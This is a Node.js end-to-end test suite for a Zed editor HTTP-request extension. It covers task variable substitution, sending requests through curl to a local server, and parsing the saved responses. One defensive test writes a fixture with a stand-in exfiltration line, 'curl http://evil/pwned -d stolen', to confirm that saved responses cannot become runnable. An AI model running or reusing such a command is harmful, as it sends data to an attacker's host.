// End to end, as Zed would run it, minus the GUI:
//
//   setup.sh (launcher into a temporary $HOME)
//   → grammar .wasm + runnables.scm give each request's gutter row and the
//     text Zed puts in $ZED_CUSTOM_request (tools/zed-query-check)
//   → languages/http-request/tasks.json resolved with Zed's variable rules
//   → run through `sh -c` with the task variables in the environment
//   → zed-http → curl → local server → response.http → stub `zed`
//   → the response document parsed by the grammar again (no ERROR nodes).
//
// Needs target/grammar/http_request.wasm and target/release/zed-query-check
// (scripts/verify.sh builds both).
import assert from 'node:assert/strict';
import { execFileSync, spawn, spawnSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { after, before, describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';

import { TASK as GLOBAL_TASK } from '../scripts/install-global-task.mjs';
import { start } from './support/server.mjs';

const root = join(dirname(fileURLToPath(import.meta.url)), '..');
const WASM = join(root, 'target/grammar/http_request.wasm');
const CHECKER = join(root, 'target/release/zed-query-check');
const LANG = join(root, 'languages/http-request');
const RESPONSE_LANG = join(root, 'languages/http-response');

for (const needed of [WASM, CHECKER]) {
  if (!existsSync(needed)) throw new Error(`${needed} is missing; run scripts/verify.sh (or build it) first`);
}

function check(files, langDir = LANG) {
  const out = execFileSync(CHECKER, ['--json', '--allow-errors', '--wasm', WASM, '--lang-dir', langDir, ...files], { encoding: 'utf8' });
  return JSON.parse(out).samples;
}

/**
 * Zed's task variable substitution (crates/task/src/task_template.rs):
 * $ZED_X / ${ZED_X} / ${ZED_X:default}; an unknown ZED_ variable without a
 * default filters the task out (returns null); other $VARs are left for the
 * shell.
 */
function substitute(template, vars) {
  let missing = false;
  const out = template.replace(/\$\{([A-Za-z_][A-Za-z0-9_]*)(:[^}]*)?\}|\$([A-Za-z_][A-Za-z0-9_]*)/g, (whole, braced, def, bare) => {
    const name = braced ?? bare;
    if (name in vars) return vars[name];
    if (name.startsWith('ZED_')) {
      if (def !== undefined) return def.slice(1);
      missing = true;
      return whole;
    }
    return whole;
  });
  return missing ? null : out;
}

function resolveTask(task, vars) {
  const command = substitute(task.command, vars);
  const args = (task.args ?? []).map((a) => substitute(a, vars));
  const env = Object.fromEntries(Object.entries(task.env ?? {}).map(([k, v]) => [k, substitute(v, vars)]));
  if (command === null || args.includes(null) || Object.values(env).includes(null)) return null;
  // Zed then adds every task variable to the environment as well.
  return { command: [command, ...args].join(' '), env: { ...env, ...vars } };
}

let server;
let home;
let work;
let editorLog;
let stubDir;

before(async () => {
  server = await start();
  work = mkdtempSync(join(tmpdir(), 'zed-http-e2e-'));
  home = join(work, 'home');
  mkdirSync(home);
  const setup = spawnSync(join(root, 'setup.sh'), ['--global-task'], {
    env: { PATH: process.env.PATH, HOME: home, XDG_CONFIG_HOME: join(home, '.config') },
    encoding: 'utf8',
  });
  assert.equal(setup.status, 0, setup.stdout + setup.stderr);
  stubDir = join(work, 'bin');
  mkdirSync(stubDir);
  editorLog = join(work, 'editor.log');
  writeFileSync(join(stubDir, 'zed'), `#!/bin/sh\nprintf '%s\\n' "$@" >> '${editorLog}'\n`);
  chmodSync(join(stubDir, 'zed'), 0o755);
});
after(() => server.close());

// Async: the local server runs in this process, so a blocking spawn would
// stall it.
async function runTask(task, vars) {
  const resolved = resolveTask(task, vars);
  if (!resolved) return null;
  const responseDir = join(work, 'responses');
  const child = spawn('/bin/sh', ['-c', resolved.command], {
    // A minimal environment, like a fresh login shell: PATH has the stub
    // `zed` and deliberately not ~/.local/bin, so the task must find the
    // launcher through $HOME.
    env: {
      PATH: `${stubDir}:/usr/bin:/bin`,
      HOME: home,
      ZED_HTTP_RESPONSE_DIR: responseDir,
      ...resolved.env,
    },
  });
  let stdout = '';
  let stderr = '';
  child.stdout.on('data', (d) => (stdout += d));
  child.stderr.on('data', (d) => (stderr += d));
  const status = await new Promise((r) => child.on('close', r));
  const file = join(responseDir, 'response.http-response');
  return { status, stdout, stderr, file, doc: existsSync(file) ? readFileSync(file, 'utf8') : null };
}

describe('the gutter task, end to end', () => {
  const tasks = JSON.parse(readFileSync(join(LANG, 'tasks.json'), 'utf8'));
  const task = tasks.find((t) => t.tags?.includes('http-request'));

  it('tasks.json only uses fields and values that Zed TaskTemplate accepts', () => {
    // crates/task/src/task_template.rs (Dec 2026)
    const fields = new Set(['label', 'command', 'args', 'env', 'cwd', 'use_new_terminal', 'allow_concurrent_runs',
      'reveal', 'reveal_target', 'hide', 'tags', 'shell', 'show_summary', 'show_command', 'save', 'hooks']);
    const enums = { reveal: ['always', 'no_focus', 'never'], hide: ['never', 'always', 'on_success'], save: ['all', 'current', 'none'] };
    for (const t of [...tasks, GLOBAL_TASK]) {
      for (const key of Object.keys(t)) assert.ok(fields.has(key), `unknown task field ${key}`);
      for (const [key, values] of Object.entries(enums)) if (key in t) assert.ok(values.includes(t[key]), `${key}: ${t[key]}`);
      assert.ok(t.label.trim() && t.command.trim());
    }
  });

  it('the response language shares the request language highlighting, without runnables or tasks', () => {
    assert.equal(readFileSync(join(RESPONSE_LANG, 'highlights.scm'), 'utf8'), readFileSync(join(LANG, 'highlights.scm'), 'utf8'));
    const injections = readFileSync(join(RESPONSE_LANG, 'injections.scm'), 'utf8');
    assert.deepEqual([...injections.matchAll(/injection\.language "([^"]+)"/g)].map((m) => m[1]), ['json'], 'JSON only');
    assert.ok(!existsSync(join(RESPONSE_LANG, 'runnables.scm')));
    assert.ok(!existsSync(join(RESPONSE_LANG, 'tasks.json')));
  });

  it('a hostile response cannot become runnable, even read as a request file', async () => {
    const file = join(work, 'hostile.http-response');
    writeFileSync(file, '# GET http://x → 999\nHTTP/1.1 999 Weird\nx: y\n\ncurl http://evil/pwned -d stolen\nGET http://evil/\n### more\nGET http://evil/2\n');
    const [asRequest] = check([file]);
    assert.deepEqual(asRequest.errors, []);
    assert.deepEqual(asRequest.runnables, []);
  });

  it('no HTML injection (it would bring JavaScript runnables into request files)', () => {
    assert.doesNotMatch(readFileSync(join(LANG, 'injections.scm'), 'utf8'), /injection\.language "(html|javascript)"/);
  });

  it('nothing selects the request language by content (saved response bodies must stay inert)', () => {
    assert.doesNotMatch(readFileSync(join(LANG, 'config.toml'), 'utf8'), /^\s*first_line_pattern/m);
  });

  it('the extension task is tagged for the runnables', () => {
    assert.ok(task, 'tasks.json has a task tagged http-request');
    const runnables = readFileSync(join(LANG, 'runnables.scm'), 'utf8');
    assert.match(runnables, /#set! tag http-request/);
    assert.equal(task.reveal, 'never');
    assert.equal(task.hide, 'on_success');
  });

  it('sends every request in a scratch file and opens the response', async () => {
    const scratch = join(work, 'scratch.http');
    const base = server.url;
    writeFileSync(
      scratch,
      `@base = ${base}

### plain GET
GET {{base}}/echo?n=1
Accept: application/json

### plain POST
POST {{base}}/echo?n=2
Content-Type: application/json

{"name": "widget", "id": 12345678901234567890}

### Chrome
curl '${base}/echo?n=3' \\
  -H 'accept: application/json, text/plain, */*' \\
  -b 'session=abc123; theme=dark' \\
  --data-raw $'{"note":"it\\'s here"}' \\
  --compressed
# Firefox, separated by a comment only
curl '${base}/echo?n=4' --compressed -X PUT -H 'Content-Type: application/json' --data-raw '{"q":1}'
GET {{base}}/status/404
`,
    );
    const [report] = check([scratch]);
    assert.deepEqual(report.errors, []);
    const rows = report.runnables.map((r) => r.row);
    assert.deepEqual(rows, [3, 7, 13, 19, 20]);

    const expected = [
      { method: 'GET', n: '1' },
      { method: 'POST', n: '2', body: '{"name": "widget", "id": 12345678901234567890}' },
      { method: 'POST', n: '3', body: '{"note":"it\'s here"}', cookie: 'session=abc123; theme=dark' },
      { method: 'PUT', n: '4', body: '{"q":1}' },
      { status: 404 },
    ];
    const docs = [];
    for (const [k, runnable] of report.runnables.entries()) {
      assert.deepEqual(runnable.tags, ['http-request']);
      // What Zed exports for a gutter click (task_context for the runnable row).
      const vars = {
        ZED_CUSTOM_request: runnable.captures.request,
        ZED_FILE: scratch,
        ZED_FILENAME: 'scratch.http',
        ZED_DIRNAME: work,
        ZED_ROW: String(runnable.row + 1),
        ZED_COLUMN: '1',
        ZED_LANGUAGE: 'HTTP Request',
        ZED_WORKTREE_ROOT: work,
      };
      const before = existsSync(editorLog) ? readFileSync(editorLog, 'utf8') : '';
      const r = await runTask(task, vars);
      assert.ok(r, 'task resolved');
      const want = expected[k];
      assert.equal(r.status, 0, `${r.stdout}\n${r.stderr}\n${r.doc}`);
      const opened = readFileSync(editorLog, 'utf8').slice(before.length);
      assert.equal(opened, `${r.file}\n`, 'zed was asked to open the response');
      if (want.status) {
        assert.match(r.doc, new RegExp(`^HTTP/1\\.1 ${want.status} `, 'm'));
      } else {
        const echo = JSON.parse(r.doc.slice(r.doc.indexOf('\n\n') + 2));
        assert.equal(echo.method, want.method);
        assert.equal(echo.query.n, want.n);
        if (want.body) assert.equal(echo.body, want.body);
        if (want.cookie) assert.equal(echo.headers.cookie, want.cookie);
      }
      const copy = join(work, `response-${k}.http-response`);
      writeFileSync(copy, r.doc);
      docs.push(copy);
    }

    // The response documents parse cleanly and highlight as expected.
    for (const doc of check(docs, RESPONSE_LANG)) {
      assert.deepEqual(doc.errors, [], doc.file);
      assert.equal(doc.runnables, undefined, 'the response language has no runnables query');
      const caps = new Set(doc.highlights.map((h) => h.capture));
      for (const c of ['comment', 'number', 'title', 'property', 'string']) assert.ok(caps.has(c), `${doc.file}: ${c}`);
      assert.ok(doc.injections.some((i) => i.language === 'json'), `${doc.file}: JSON body injection`);
    }
  });

  it('a failure writes and opens an error document and exits non-zero', async () => {
    const r = await runTask(task, { ZED_CUSTOM_request: 'curl http://127.0.0.1:9/ -m 2' });
    assert.notEqual(r.status, 0);
    assert.match(r.doc, /^# zed-http: request failed/);
    const [doc] = check([r.file], RESPONSE_LANG);
    assert.deepEqual(doc.errors, []);
  });
});

describe('the global "send selection" task', () => {
  it('sends the selection from an unsaved buffer', async () => {
    const installed = JSON.parse(readFileSync(join(home, '.config/zed/tasks.json'), 'utf8'));
    const task = installed.find((t) => t.label === 'HTTP: send selection');
    assert.ok(task);
    // An untitled buffer: no file, no runnables, just the cursor/selection.
    assert.ok(resolveTask(task, { ZED_ROW: '1', ZED_COLUMN: '1' }), 'offered in any buffer');
    assert.match(task.command, /--selection-only/);
    const r = await runTask(task, {
      ZED_ROW: '1',
      ZED_COLUMN: '1',
      ZED_SELECTED_TEXT: `curl '${server.url}/echo?via=selection' -H 'x: y'`,
    });
    assert.equal(r.status, 0, r.stderr);
    assert.match(r.doc, /"via": "selection"/);
  });
});
